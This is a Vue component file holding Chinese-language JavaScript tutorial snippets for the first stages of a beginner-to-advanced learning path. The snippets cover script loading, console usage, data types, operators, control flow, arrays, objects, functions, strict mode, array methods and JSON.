<script setup lang="ts">
/**
 * ============================================
 *  ES2026+ JavaScript 从零基础 → 源码级精通
 * ============================================
 * 完整 13 阶段学习路线，每个关键阶段配备交互式 Demo。
 *
 * 阶段划分：
 *   1.  通用计算机知识（1天）
 *   2.  JS 基础语法（5~7天）★ 核心
 *   3.  ES5 完整语法体系（3天）
 *   4.  ES2015~ES2026 逐年特性（全覆盖）
 *   5.  JS 内置对象深度拆解（4天）
 *   6.  JS 异步体系（5天）★ 重点
 *   7.  双环境：浏览器 BOM/DOM + Node.js（7天）
 *   8.  JS 底层核心原理（8~10天）★ 拔高
 *   9.  TypeScript 7 衔接（5天）→ 见 TypeScriptDemos
 *   10. 手写原生 API & 设计模式（5天）
 *   11. JS 工程化体系（4天）
 *   12. 性能优化 & 安全（4天）
 *   13. 全栈综合实战（7~10天）
 */

import { ref, reactive, onMounted, onBeforeUnmount } from 'vue'
import CodeBlock from '@/components/CodeBlock.vue'

// ==================== 阶段 1&2 代码常量（供 CodeBlock 组件使用） ====================

const codeS1_1_1 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  程序 (Program) = 指令的集合                                  ║
 * ║  用特定语法（编程语言）告诉计算机一步步做什么                    ║
 * ╚═══════════════════════════════════════════════════════════════╝
 *
 * 📌 编程语言分类（按执行方式）
 *
 * 【编译型语言】C / C++ / Rust / Go
 *   源代码 ──▶ 编译器 ──▶ 可执行文件 ──▶ 直接运行（性能高）
 *   特点：开发慢、运行快、一次编译到处使用（同平台）
 *
 * 【解释型语言】JavaScript / Python
 *   源代码 ──▶ 解释器 ──▶ 逐行翻译执行
 *   特点：开发快、跨平台、但运行时逐行翻译较慢
 *
 * ⚡ JS 特殊之处：JIT（即时编译）
 *   V8 引擎不是纯解释器！它先快速编译 → 运行时监测热点代码 → 优化重编译
 *   结论：JS 是「解释型语言 + JIT 编译优化」的混合体
 */`

const codeS1_1_2 = `/*
 * 📌 JS 历史
 *   1995 年，Brendan Eich 在 Netscape 公司用 10 天创造了 JavaScript 原型
 *   原名 Mocha → LiveScript → JavaScript（蹭当时 Java 热度）
 *   ⚠️ Java 和 JavaScript 是两种完全不同的语言！
 *
 * 📌 标准化
 *   1997 年提交给 ECMA 国际组织，标准名称为 ECMAScript
 *   每年 6 月发布新版本：ES6 (2015) → ES2016 → ... → ES2026
 *
 * 📌 运行载体 — V8 引擎（C++ 编写，将 JS 编译为机器码）
 *   ┌──────────────┐     ┌──────────────┐
 *   │ Google Chrome │     │   Node.js     │
 *   │  浏览器环境    │     │  服务器环境    │
 *   └──────┬───────┘     └──────┬───────┘
 *          └──────────┬──────────┘
 *              ┌──────┴──────┐
 *              │   V8 引擎    │
 *              └─────────────┘
 *   同一份 JS 代码，既能在浏览器跑，也能在服务器跑 — 全栈的基石
 */`

const codeS1_1_3 = `/*
 * 把网页想象成建房子：
 *
 * 🧱 HTML（超文本标记语言）→ 钢筋水泥（结构）
 *   <div>、<p>、<button>、<img> ...
 *   决定了「页面上有什么元素」
 *
 * 🎨 CSS（层叠样式表）→ 装修装饰（样式）
 *   color、font-size、background、display: flex ...
 *   决定了「元素长什么样」
 *
 * ⚡ JS（JavaScript）→ 水电系统（行为）
 *   点击按钮、表单验证、网络请求、动态渲染 ...
 *   决定了「页面能做什么交互」
 */

// 三者协作示例（HTML结构 + CSS样式 + JS事件）
// prettier-ignore
const btn = '<button id="btn" style="background:blue;color:white" onclick="alert(\'clicked!\')">点我</button>'
//        ↑ HTML结构          ↑ CSS内联样式                ↑ JS行内事件
console.log(btn)`

const codeS1_1_4 = `/*
 * JS 三种书写位置（优先级：外部文件 > 内嵌 > 行内）
 */

// ❌ 方式一：行内（不推荐）
// <button onclick="alert('hello')">按钮</button>
// 缺点：HTML 和 JS 混在一起，难以维护，无法复用

// ⚠️ 方式二：内嵌 <script>（仅小型 Demo）
// <script>
console.log('Hello World')
// <\/script>
// 缺点：页面逻辑和结构不分离，多页面无法共享

// ✅ 方式三：外部 .js 文件（推荐！）
// <script src="./app.js"><\/script>
// 优点：结构和逻辑分离、可复用、浏览器可缓存

console.log('最佳实践：生产环境都用外部 .js 文件引入')`

const codeS1_1_5 = `/*
 * <script> 加载属性对比
 *
 * ┌──────────┬──────────┬────────────┬──────────┐
 * │   属性   │ 下载时机  │  执行时机   │ 执行顺序  │
 * ├──────────┼──────────┼────────────┼──────────┤
 * │ (无)     │ 立即     │ 下载后立即  │ 文档顺序  │
 * │ defer    │ 并行     │ DOM解析完后 │ 文档顺序  │
 * │ async    │ 并行     │ 下载完立即  │ 谁先下完  │
 * └──────────┴──────────┴────────────┴──────────┘
 */

// 【默认 <script>】最差体验
// HTML 解析到 <script> → 暂停解析 → 下载 JS → 执行 JS → 继续解析 HTML
// 问题：JS 阻塞 DOM 渲染，白屏时间长

// 【<script defer>】✅ 最常用
// HTML 解析中 → 并行下载 JS → 等 DOM 全部解析完 → 按顺序执行
// 适用：依赖 DOM 的代码，保证执行顺序

// 【<script async>】独立脚本
// HTML 解析中 → 并行下载 JS → 下载完立即执行（暂停 HTML）
// 适用：独立第三方脚本（统计、广告），不关心顺序

// 【<script type="module">】🆕 ES 模块
// 自动 defer 行为 + 支持 import/export + 严格模式默认开启
console.log('默认用 defer，独立脚本用 async')`

const codeS1_1_6 = `/*
 * Chrome DevTools（F12 打开）
 *
 * 📌 Console 面板
 */
console.log('普通日志')
console.warn('警告（黄色图标 ⚠️）')
console.error('错误（红色图标 ❌）')
console.table([{ id: 1, name: 'A' }, { id: 2, name: 'B' }]) // 表格化打印
console.dir(document.body)  // 查看 DOM 的 JS 属性树

// console.time('loop')
// for (let i = 0; i < 1000000; i++) {}
// console.timeEnd('loop')  // → "loop: 2.345ms"

/*
 * 📌 Sources 面板
 * 左侧文件树 → 点击行号打断点 → 右侧 Watch 看变量 → Step 逐步执行
 *
 * 📌 VSCode 推荐插件
 * ESLint       — 代码规范校验（自动检测语法和风格问题）
 * Prettier     — 代码格式化（保存时自动排版）
 * Vue Official — Vue 官方插件（语法高亮 + 智能提示）
 *
 * settings.json 推荐配置：
 * { "editor.formatOnSave": true }
 */`

const codeS1_2_1 = `// === console 家族（开发调试主力，日常最常用） ===

console.log('Hello World')                     // 普通日志，最常用
console.log({ name: '张三', age: 28 })          // 打印对象，可展开查看

console.warn('这是一个警告')                    // 黄色背景 ⚠️，标记潜在问题
console.error('这是一个错误')                   // 红色背景 ❌，标记出错位置

console.table([                                // 表格形式打印，非常直观
  { id: 1, name: 'A' },
  { id: 2, name: 'B' }
])
// ┌────┬────┬──────┐
// │idx │ id │ name │
// ├────┼────┼──────┤
// │ 0  │ 1  │ 'A'  │
// │ 1  │ 2  │ 'B'  │
// └────┴────┴──────┘

console.dir(document.body)                     // 查看 DOM 元素的 JS 属性树

// 性能计时
console.time('loop')
for (let i = 0; i < 1000000; i++) { /* 空循环 */ }
console.timeEnd('loop')                        // → "loop: ~2ms"

// === 其他输出方式（较少使用） ===
alert('浏览器弹窗，会阻塞页面！')               // 不推荐调试用
document.write('直接写入文档流，可能覆盖页面')    // 几乎禁用
const name = prompt('请输入你的名字：')          // 返回用户输入字符串
const ok = confirm('确定要删除吗？')            // 返回 true / false`

const codeS1_2_2 = `// === 注释的作用 ===
// ① 解释代码意图（给自己和同事看）
// ② 临时禁用代码（调试时快速开关功能）
// ③ 生成 API 文档（JSDoc 格式）

// === 方式一：单行注释 ===（Ctrl + / 快捷键）
let userName = '张三'  // 这是变量名

// === 方式二：多行注释 ===（Shift + Alt + A 快捷键）
/*
 * 这段代码用于计算用户积分
 * 逻辑较复杂，请勿随意修改
 */

// === 方式三：JSDoc 文档注释 ===
/**
 * 计算两个数之和
 * @param {number} a - 第一个加数
 * @param {number} b - 第二个加数
 * @returns {number} 两数之和
 */
function add(a, b) {
  return a + b
}

// ⚠️ 注释不是越多越好 — 好代码应该自解释
// 注释补的是「为什么这样做」而非「做了什么」`

const codeS1_2_3 = `// === JS 分号规则：ASI 自动分号插入 ===
// JS 语句末尾可以不写分号 — 引擎会自动补（ASI: Automatic Semicolon Insertion）
// 但强烈建议手动写分号！ASI 有时会猜错你的意图 ⚠️

// === 坑 1：return 后面换行 ===
function badReturn() {
  return       // ← ASI 在这里自动插了分号！
  { name: '张三' }
}
console.log(badReturn())  // → undefined（并没返回对象！）

// ✅ 正确写法：return 和返回值必须在同一行开头
function goodReturn() {
  return {
    name: '张三'
  }
}
console.log(goodReturn()) // → { name: '张三' }

// === 坑 2：自执行函数括号前 ===
const a = 1
;(function () { console.log('hi') })()  // ← 前面加分号！
// 如果不加分号：ASI 认为 1 是个函数调用 → TypeError

// === 坑 3：数组换行开头 ===
const b = 1
;[1, 2, 3].forEach(n => console.log(n)) // ← 前面加分号！
// 如果不加分号：没有自动插入，b[1,2,3] 会报错

console.log('结论：每条语句末尾手动加分号，省心')`

const codeS1_2_4 = `// === 标识符硬性规则 ===

// ✅ 允许：字母、数字、下划线、美元符
let name = '张三'
let _private = '下划线开头'
let $element = '美元符开头'

// ✅ Unicode 字母也支持（合法，但不推荐纯中文）
const 名字 = '张三'

// ❌ 不能以数字开头：let 1name → 报错
// ❌ 不能是关键字：let const = 1 → 报错
// ❌ 不能含空格或运算符：my-name、my name → 报错

// === 命名风格规范（全行业遵守） ===

// 小驼峰 camelCase —— 变量、函数、方法
let userName = '张三'

function getUserInfo() {
  return { name: userName }
}

// 大驼峰 PascalCase —— 类、构造函数、组件
class UserModel {
  constructor(name) {
    this.name = name
  }
}

// 全大写 UPPER_SNAKE —— 常量、配置值
const MAX_COUNT = 100
const API_BASE_URL = 'https://api.example.com'

// 前缀约定
const isLoading = true   // is/has 前缀 → 布尔
const $btn = document.getElementById('btn') // $ 前缀 → DOM 引用
// _ 前缀 → 约定私有属性：this._data = {}

console.log('核心：见名知意！getUser() 优于 getU()')`

const codeS1_2_5 = `// === JS 保留关键字（不能用作变量名） ===
// 声明类：let const var function class
// 控制类：if else switch case default
// 循环类：for while do break continue
// 比较类：true false null undefined
// 异常类：try catch finally throw Error
// 异步类：async await yield return
// 模块类：import export default from as
// 其他：  this new delete typeof instanceof void super extends debugger
//        with（已禁用，不要用！）

// === JS 严格区分大小写 ===
let name = '张三'
let Name = '李四'    // ✅ 这是两个完全不同的变量！
console.log(name)    // → '张三'
console.log(Name)    // → '李四'

// typeof vs Typeof      → typeof 是关键字，Typeof 不是
// function vs Function  → function 是关键字，Function 是内置对象
// null vs NULL vs Null  → 只有 null 是关键字

console.log(typeof 123)  // → 'number'
console.log(typeof Name) // → 'string'（注意大小写！）`

const codeS1_2_practice = `// === 练习 1：搭建 VSCode 开发环境 ===
// ① 安装插件：ESLint、Prettier、Vue Official
// ② 配置 settings.json：
//    { "editor.formatOnSave": true, "editor.defaultFormatter": "esbenp.prettier-vscode" }
// ③ 新建 hello.js，写以下代码：
console.log('Hello JS!')
// ④ 终端运行：node hello.js → 看到输出即成功 🎉

// === 练习 2：HTML 中三种方式书写 JS ===
// 方式A — 行内：
// <button onclick="console.log('行内事件')">按钮</button>
// → 观察：点击按钮时才执行

// 方式B — 内嵌 script（放在 body 底部）：
// <script>console.log('B: 内嵌脚本', document.body)<\/script>
// → 观察：放在顶部时 body 为 null，放底部才有值

// 方式C — 外部文件：
// <script src="./app.js" defer><\/script>
// → 对比加 vs 不加 defer，观察 DOM 是否可用

console.log('🎯 验收：能用 VSCode 写 JS 并通过 node 运行，理解三种加载区别')`

// ==================== 阶段 2 代码常量 ====================

const codeS2_1_1 = `// === 2.1.1 变量声明：var / let / const ===

// var — ES5 老语法（不推荐新代码使用）
var a = 1
// 特点：① 变量提升（声明提到作用域顶部，初始值 undefined）
//        ② 函数作用域（块 {} 挡不住）
//        ③ 可重复声明（同名 var 不报错）

// let — 现代变量声明（可变，99% 场景用这个）
let b = 2
// 特点：① TDZ 暂死区（声明前访问 → ReferenceError）
//        ② 块级作用域（{} 内有效）
//        ③ 不可重复声明

// const — 常量声明（不可重新赋值，但引用类型内部可改）
const PI = 3.14
const obj = { name: '张三' }
obj.name = '李四'  // ✅ 允许！const 锁的是引用，不是内部值
// obj = {}          // ❌ TypeError: Assignment to constant variable

// TDZ（暂时性死区）演示
// {
//   console.log(x)  // ❌ ReferenceError: Cannot access 'x' before initialization
//   let x = 1        // TDZ 结束
//   console.log(x)   // ✅ 1
// }

console.log('推荐：默认用 const，需要改值时用 let，永远不用 var')`

const codeS2_1_2 = `// === 2.1.2 7 大原始基本数据类型 ===
// String  Number  Boolean  Null  Undefined  Symbol  BigInt
// （原始类型存储在栈中，按值访问，不可变）

// ── Number：所有数字都是 64 位浮点数 ──
const dec = 42        // 十进制
const bin = 0b1010    // 二进制 → 10
const oct = 0o52      // 八进制 → 42
const hex = 0x2a      // 十六进制 → 42

console.log(typeof NaN)         // → 'number'（NaN 是 Number 类型！）
console.log(NaN === NaN)        // → false（唯一不自等的值）
console.log(Number.isNaN(NaN))  // → true（正确判断方式）

console.log(1 / 0)              // → Infinity
console.log(-1 / 0)             // → -Infinity

// ⚠️ IEEE754 浮点精度丢失
console.log(0.1 + 0.2)          // → 0.30000000000000004
console.log(0.1 + 0.2 === 0.3)  // → false
// 修复：用整数运算或 Number.EPSILON 判断误差范围

// ── Null vs Undefined 语义区别 ──
const n = null         // 人为赋值的"空值"
let u                 // 系统默认的"未定义"
console.log(typeof null)       // → 'object'（历史 bug，无法修复）
console.log(typeof undefined)  // → 'undefined'
console.log(n == u)   // → true（宽松相等）
console.log(n === u)  // → false（严格相等）

// ── Symbol（ES6）—— 唯一值 ──
const s1 = Symbol('id')
const s2 = Symbol('id')
console.log(s1 === s2)         // → false（每次都创建全新值）
// 用途：对象私有属性键、避免命名冲突

// ── BigInt（ES2020）—— 大整数 ──
const big = 123n
const big2 = BigInt(123)
console.log(9007199254740993n)  // 超过 Number.MAX_SAFE_INTEGER 也能精确表示
// ⚠️ BigInt 和 Number 不能混运算

// ── 模板字符串 ──
const name = '张三'
const greeting = \`你好，\${name}！
这是多行文本，
不需要 \\n 换行。\`
console.log(greeting)`

const codeS2_1_3 = `// === 2.1.3 引用数据类型 ===
// Object  Array  Function  Date  RegExp  Map  Set ...
// （引用类型存储在堆中，按引用访问）

// ── 关键区别：原始类型 vs 引用类型 ──
// 原始类型：独立副本
let p1 = 1
let p2 = p1
p2 = 2
console.log(p1)  // → 1（p1 不受影响）

// 引用类型：共享引用
const arr1 = [1]
const arr2 = arr1
arr2.push(2)
console.log(arr1)  // → [1, 2]（arr1 也被改了！）

// 用 const 声明引用类型
const arr = [1, 2, 3]
arr.push(4)        // ✅ 允许！const 锁引用，不锁内容
console.log(arr)   // → [1, 2, 3, 4]
// arr = [5, 6]    // ❌ TypeError: Assignment to constant variable

// 浅拷贝方式（仅拷贝第一层）
const copy = [...arr]        // 展开运算符
const copy2 = arr.slice()    // slice 无参
console.log(copy)            // → [1, 2, 3, 4]`

const codeS2_1_4 = `// === 2.1.4 数据检测方法 ===

// typeof — 快速检测（但有 3 个陷阱）
console.log(typeof 42)           // → 'number'
console.log(typeof 'hello')      // → 'string'
console.log(typeof true)         // → 'boolean'
console.log(typeof undefined)    // → 'undefined'
console.log(typeof Symbol('id')) // → 'symbol'
console.log(typeof 123n)         // → 'bigint'

console.log(typeof null)         // → 'object'  ← 陷阱1：历史 bug
console.log(typeof [1, 2, 3])    // → 'object'  ← 陷阱2：无法细分
console.log(typeof { a: 1 })     // → 'object'
console.log(typeof /regex/)      // → 'object'  ← 陷阱3（部分环境返回）
console.log(typeof function(){}) // → 'function'（函数单独识别）

// Object.prototype.toString.call() — 最精准
console.log(Object.prototype.toString.call([]))     // → '[object Array]'
console.log(Object.prototype.toString.call({}))     // → '[object Object]'
console.log(Object.prototype.toString.call(null))   // → '[object Null]'
console.log(Object.prototype.toString.call(new Date())) // → '[object Date]'

// instanceof — 检测原型链
console.log([] instanceof Array)   // → true
console.log({} instanceof Object)  // → true
console.log([] instanceof Object)  // → true（数组也是对象！）
// 原理：检查 prototype 属性是否出现在对象的原型链上`

const codeS2_1_5 = `// === 2.1.5 数据转换 ===

// ── 隐式转换（== 运算、算术运算自动触发）──
console.log(1 + '2')       // → '12'（字符串拼接优先）
console.log('5' - 2)       // → 3（- 触发 Number 转换）
console.log('6' * '3')     // → 18（都用 Number() 转）
console.log(true + 1)      // → 2（true → 1）
console.log(false + 1)     // → 1（false → 0）

// ⚠️ == 宽松相等有隐式转换，强烈推荐用 ===
console.log(0 == '0')      // → true（字符串 '0' → 数字 0）
console.log(0 == [])       // → true（[] → '' → 0）
console.log(0 === '0')     // → false（类型不同，直接返回 false）
console.log(0 === [])      // → false

// ── 显式转换 ──
console.log(Number('42'))           // → 42
console.log(parseInt('42px'))       // → 42（解析到非数字停止）
console.log(parseFloat('3.14m'))    // → 3.14
console.log(String(123))            // → '123'
console.log(Boolean(0))             // → false
console.log(!!'hello')              // → true（双非快捷转布尔）

// ── 6 大假值（Falsy）真值表 ──
console.log(Boolean(false))     // → false
console.log(Boolean(0))         // → false
console.log(Boolean(''))        // → false
console.log(Boolean(null))      // → false
console.log(Boolean(undefined)) // → false
console.log(Boolean(NaN))       // → false
// 其余所有值都是 Truthy（包括 '0', 'false', [], {}）`

const codeS2_2 = `// === 2.2 运算符全集 ===

// ① 算术运算符：+ - * / %（取余）**（幂）
console.log(10 % 3)      // → 1
console.log(2 ** 10)     // → 1024

// 自增/自减：前置（先运算再返回）vs 后置（先返回再运算）
let i = 1
console.log(++i)         // → 2（前置：先加再返回）
console.log(i++)         // → 2（后置：先返回再加，i 变为 3）

// ② 赋值运算符：= += -= *= /=
let x = 10
x += 5   // 等价 x = x + 5
console.log(x)           // → 15

// ③ 比较运算符：=== 严格相等 vs == 宽松相等
console.log(1 === 1)     // → true
console.log(1 === '1')   // → false（类型不同）
console.log(1 == '1')    // → true（有隐式转换）

// ④ 逻辑运算符 && || !（短路运算）
console.log(false && console.log('不会执行')) // → false（短路）
console.log(true || console.log('不会执行'))  // → true（短路）
const name = '' || '游客'
console.log(name)        // → '游客'（常用默认值技巧）

// ⑤ 三元运算符：条件 ? 真值 : 假值
const age = 20
const status = age >= 18 ? '成年' : '未成年'
console.log(status)      // → '成年'

// ⑥ 位运算符：& | ^ ~ << >> >>>（底层二进制运算）
console.log(5 & 3)       // → 1（0101 & 0011 = 0001）

// ⑦ 可选链 ?. / 空值合并 ?? / ??=
const user = { profile: null }
console.log(user?.profile?.name)  // → undefined（安全访问）
console.log(user.profile ?? '默认值')   // → null（?? 只认 null/undefined）
console.log(0 ?? '默认')          // → 0（0 不是 null/undefined）
// console.log(0 || '默认')       // → '默认'（|| 认所有 falsy）`

const codeS2_3 = `// === 2.3 流程控制 ===

// ── 分支结构 ──
const score = 85

// if / else if / else
if (score >= 90) {
  console.log('优秀')
} else if (score >= 60) {
  console.log('及格')    // ← 命中！
} else {
  console.log('不及格')
}

// switch（注意：无 break 会穿透！）
const day = 3
switch (day) {
  case 1:
    console.log('星期一')
    break         // ← 必须加 break！
  case 3:
    console.log('星期三') // ← 命中
    break
  default:
    console.log('其他')
}

// ── 循环结构 ──
// for：初始化 → 条件判断 → 执行体 → 更新 → 条件判断...
for (let i = 0; i < 3; i++) {
  console.log(\`第 \${i} 次循环\`)
}

// while：先判断，可能一次都不执行
let j = 0
while (j < 3) {
  console.log(\`while: \${j}\`)
  j++
}

// do...while：先执行一次再判断（至少执行一次）
let k = 0
do {
  console.log(\`do-while: \${k}\`)
  k++
} while (k < 3)

// ── 循环控制 ──
for (let i = 0; i < 5; i++) {
  if (i === 2) continue  // 跳过 i=2
  if (i === 4) break     // i=4 时终止
  console.log(i)         // → 0, 1, 3
}`

const codeS2_4 = `// === 2.4 数组基础 ===

// ── 创建 & 访问 ──
const arr = [1, 2, 3]
console.log(arr[0])      // → 1（下标从 0 开始）
console.log(arr.length)  // → 3（length 可写！）

// arr.length = 2         // 截断数组
// console.log(arr)       // → [1, 2]

// ── 基础增删 API ──
const list = [1, 2, 3]

list.push(4)             // 尾部添加 → 返回新 length
console.log(list)        // → [1, 2, 3, 4]

console.log(list.pop())  // → 4（尾部删除，返回删除元素）

list.unshift(0)          // 头部添加 → 返回新 length（慢，整体移位）
console.log(list)        // → [0, 1, 2, 3]

console.log(list.shift())// → 0（头部删除，慢）

// splice — 万能增删改
const arr2 = [1, 2, 3, 4, 5]
arr2.splice(2, 1, 'x')   // 从下标2删1个，插入'x'
console.log(arr2)        // → [1, 2, 'x', 4, 5]

// slice — 截取子数组（不改变原数组，返回新数组）
const arr3 = [1, 2, 3, 4, 5]
console.log(arr3.slice(1, 3))  // → [2, 3]
console.log(arr3)              // → [1, 2, 3, 4, 5]（原数组不变）

// ── 遍历方式 ──
const items = ['a', 'b', 'c']
for (let i = 0; i < items.length; i++) {
  console.log(items[i])          // 经典 for
}
for (const item of items) {
  console.log(item)              // for...of 遍历值（推荐，ES6）
}`

const codeS2_5 = `// === 2.5 对象基础 ===

// ── 创建 & 属性操作 ──
const user = { name: '张三', age: 28 }

// 读
console.log(user.name)       // → '张三'
console.log(user['age'])     // → 28（方括号支持动态属性名）

// 增
user.email = 'zhang@test.com'
console.log(user.email)

// 改
user.age = 29

// 删
delete user.email
console.log(user.email)      // → undefined

// 查
console.log('name' in user)  // → true
console.log('email' in user) // → false

// ── . 语法 vs [] 语法 ──
// obj.name   — 简单，键名必须是合法标识符
// obj['key'] — 支持变量/表达式/含特殊字符的键
const key = 'name'
console.log(user[key])       // → '张三'（动态访问）

// ── 遍历方式 ──
for (const key in user) {
  console.log(\`\${key}: \${user[key]}\`)  // for...in 遍历键
}

console.log(Object.keys(user))    // → ['name', 'age']（键数组）
console.log(Object.values(user))  // → ['张三', 29]（值数组）
console.log(Object.entries(user)) // → [['name','张三'], ['age',29]]（键值对数组）`

const codeS2_6 = `// === 2.6 函数基础 — JS 一等公民起点 ===

// ── 三种定义方式 ──

// function 声明 — 有变量提升，调用可在定义前
console.log(add(1, 2))       // → 3（提升生效）
function add(a, b) {
  return a + b
}

// 函数表达式 — 赋值给变量，无提升
const multiply = function (a, b) {
  return a * b
}
console.log(multiply(3, 4))  // → 12

// 箭头函数 — ES6 简写，无自己的 this/arguments
const subtract = (a, b) => a - b  // 单行省略 {} 和 return
console.log(subtract(10, 3)) // → 7

// ── 参数 ──
// 默认参数
function greet(name = '游客') {
  return \`你好，\${name}！\`
}
console.log(greet())         // → '你好，游客！'
console.log(greet('张三'))    // → '你好，张三！'

// 剩余参数（真数组，替代 arguments）
function sum(...nums) {
  return nums.reduce((total, n) => total + n, 0)
}
console.log(sum(1, 2, 3, 4)) // → 10

// ── return ──
// 有 return → 返回指定值；无 return → 返回 undefined
// ⚠️ return 后面直接换行 → ASI 自动加分号，返回 undefined！

// ── 调用方式 ──
// 普通调用：add(1, 2)
// 对象方法：obj.method()
// IIFE 立即执行
const result = (function (v) {
  return v * 2
})(21)
console.log(result)          // → 42

// ── arguments 类数组对象（箭头函数没有！）──
function showArgs() {
  console.log(arguments)     // [Arguments] { '0': 1, '1': 2, '2': 3 }
  console.log(arguments.length) // → 3
}
showArgs(1, 2, 3)`

const codeS2_practice = `// === 🛠 本阶段配套实操 ===

// ── 实操 1：简易计算器（运算符 + 分支判断）──
function calc(a, op, b) {
  switch (op) {
    case '+': return a + b
    case '-': return a - b
    case '*': return a * b
    case '/': return b !== 0 ? a / b : '除数不能为 0'
    default:  return '未知运算符'
  }
}

console.log(calc(10, '+', 5))  // → 15
console.log(calc(10, '/', 0))  // → '除数不能为 0'
console.log(calc(10, '^', 3))  // → '未知运算符'

// ── 实操 2：冒泡排序 ──
function bubbleSort(arr) {
  const len = arr.length
  for (let i = 0; i < len - 1; i++) {
    for (let j = 0; j < len - 1 - i; j++) {
      if (arr[j] > arr[j + 1]) {
        ;[arr[j], arr[j + 1]] = [arr[j + 1], arr[j]]  // ES6 解构交换
      }
    }
  }
  return arr
}

console.log(bubbleSort([5, 3, 8, 1, 2]))  // → [1, 2, 3, 5, 8]

// ── 实操 3：数据类型转换坑点复现 ──
// 在 Console 中依次执行，思考每个结果背后的隐式转换规则
console.log([] + [])         // → ''（空数组转空字符串，拼接仍为空）
console.log([] + {})         // → '[object Object]'
console.log({} + [])         // → 0 或 '[object Object]'（取决于位置）
console.log(true + true)     // → 2（true → 1）
console.log(1 + '1' - 1)     // → 10（1+'1' → '11'，'11'-1 → 10）

console.log('🎯 本阶段验收：能用变量/运算符/条件/循环/数组/对象/函数独立写小型程序')`

// ==================== 阶段 3：ES5 完整语法体系 代码常量 ====================

const codeS3_1 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ES5 严格模式 "use strict"                                   ║
 * ║  在文件或函数顶部声明，启用更严格的 JS 解析和错误检查            ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

'use strict'

// ── ① 禁止意外创建全局变量 ──
// x = 10               // ❌ ReferenceError: x is not defined
let x = 10              // ✅ 必须显式声明

// ── ② 禁止删除不可删除的属性 ──
const obj = { name: 'test' }
// delete obj.name      // ❌ 严格模式下报错

// ── ③ this 不再指向全局对象 ──
function showThis() {
  'use strict'
  return this           // undefined（非严格模式会指向 window/global）
}
console.log(showThis()) // undefined

// ── ④ arguments 不可被重新赋值 ──
function fn(a, b) {
  'use strict'
  // arguments[0] = 999   // 不影响形参 a（非严格模式会同步）
  return [a, b]
}
console.log(fn(1, 2))    // [1, 2]

// ── ⑤ 禁止重复参数名 ──
// function foo(a, a) {} // ❌ SyntaxError（非严格模式允许）

// ── ⑥ 禁止 with 语句 ──
// with (Math) { }        // ❌ SyntaxError

// ── ⑦ 新增保留关键字 ──
// implements, interface, let, package, private, protected, public, static, yield

// ── ⑧ eval 不污染外部作用域 ──
eval('var localVar = 42')
// console.log(localVar) // ❌ ReferenceError（非严格模式：42）

// 📌 最佳实践：始终使用严格模式，ES Module 和 class 默认严格模式
'use strict 是一种代码质量的主动选择'
console.log('✅ ES5 严格模式知识汇总')`

const codeS3_2 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  ES5 数组高阶方法 — 5 大金刚                                ║
 * ║  forEach / map / filter / some / every / reduce              ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

const nums = [1, 2, 3, 4, 5]

// ═══════ ① forEach — 遍历，无返回值，不能 break ═══════
// 参数: (element, index, array) => {}
const result: string[] = []
nums.forEach((n, i) => {
  result.push(\`[\${i}]=\${n}\`)
})
console.log('forEach:', result.join(', '))  // "[0]=1, [1]=2, [2]=3, [3]=4, [4]=5"

// ⚠️ forEach 不能用 break/continue，只能 return 跳过当前（类似 continue）
// 如需提前退出，用 some/every 或传统的 for...of

// ═══════ ② map — 映射，返回新数组（长度不变） ═══════
console.log('map *2:', nums.map(n => n * 2))         // [2, 4, 6, 8, 10]
console.log('map toString:', nums.map(String))        // ['1', '2', '3', '4', '5']

// ═══════ ③ filter — 过滤，返回满足条件的新数组 ═══════
console.log('filter >2:', nums.filter(n => n > 2))    // [3, 4, 5]
console.log('filter 偶数:', nums.filter(n => n % 2 === 0)) // [2, 4]

// 一行过滤真假值：
console.log([0, 1, false, 2, '', 3].filter(Boolean)) // [1, 2, 3]

// ═══════ ④ some — 是否有一个满足条件（短路求值） ═══════
console.log('some(>3):', nums.some(n => n > 3))       // true
console.log('some(>10):', nums.some(n => n > 10))     // false
// 遇 true 立即停止

// ═══════ ⑤ every — 是否全部满足（短路求值） ═══════
console.log('every(>0):', nums.every(n => n > 0))     // true
console.log('every(>2):', nums.every(n => n > 2))     // false
// 遇 false 立即停止

// ═══════ ⑥ reduce — 归并，万金油方法 ═══════
// 参数: (accumulator累计值, current当前值, index索引, array原数组)
const sum = nums.reduce((acc, n) => acc + n, 0)
console.log('reduce 求和:', sum)                       // 15

const max = nums.reduce((acc, n) => acc > n ? acc : n)
console.log('reduce 求最大值:', max)                   // 5

// reduceRight: 从右往左归并
console.log('reduceRight:', nums.reduceRight((a, n) => a - n, 15)) // 0

// 💡 用 reduce 实现 map（理解本质）
const myMap = <T, U>(arr: T[], fn: (v: T) => U): U[] =>
  arr.reduce((acc: U[], v) => { acc.push(fn(v)); return acc }, [])
console.log('reduce版map:', myMap([1, 2, 3], n => n * 2)) // [2, 4, 6]

// 💡 用 reduce 实现 filter
const myFilter = <T>(arr: T[], fn: (v: T) => boolean): T[] =>
  arr.reduce((acc: T[], v) => { if (fn(v)) acc.push(v); return acc }, [])
console.log('reduce版filter:', myFilter([1, 2, 3, 4], n => n % 2 === 0)) // [2, 4]`

const codeS3_3 = `/*
 * ╔═══════════════════════════════════════════════════════════════╗
 * ║  JSON — JavaScript Object Notation（ES5 原生）               ║
 * ║  轻量级数据交换格式，JSON.stringify / JSON.parse             ║
 * ╚═══════════════════════════════════════════════════════════════╝
 */

// ═══ JSON.stringify(value, replacer?, space?) — JS → JSON 字符串 ═══

const user = {
  name: '张三',
  age: 28,
  hobbies: ['编程', '篮球'],
  active: true,
  metadata: undefined, // ⚠️ undefined → 被忽略
  fn: function () {},  // ⚠️ 函数 → 被忽略
  sym: Symbol('id'),   // ⚠️ Symbol → 被忽略
}

console.log(JSON.stringify(user, null, 2))
// 输出：
// {
//   "name": "张三",
//   "age": 28,
//   "hobbies": ["编程", "篮球"],
//   "active": true
// }

// replacer：过滤/转换属性
console.log(JSON.stringify(user, ['name', 'age']))
// '{"name":"张三","age":28}'

// ═══ JSON.parse(text, reviver?) — JSON 字符串 → JS 对象 ═══

const jsonStr = '{"name":"李四","birth":"1995-03-15","role":"admin"}'
const parsed = JSON.parse(jsonStr)
console.log('直接解析:', parsed.name) // "李四"

// reviver：在解析过程中转换值
const withDate = JSON.parse(jsonStr, (key, value) =>
  key === 'birth' ? new Date(value) : value
)
console.log('reviver 日期:', withDate.birth instanceof Date) // true

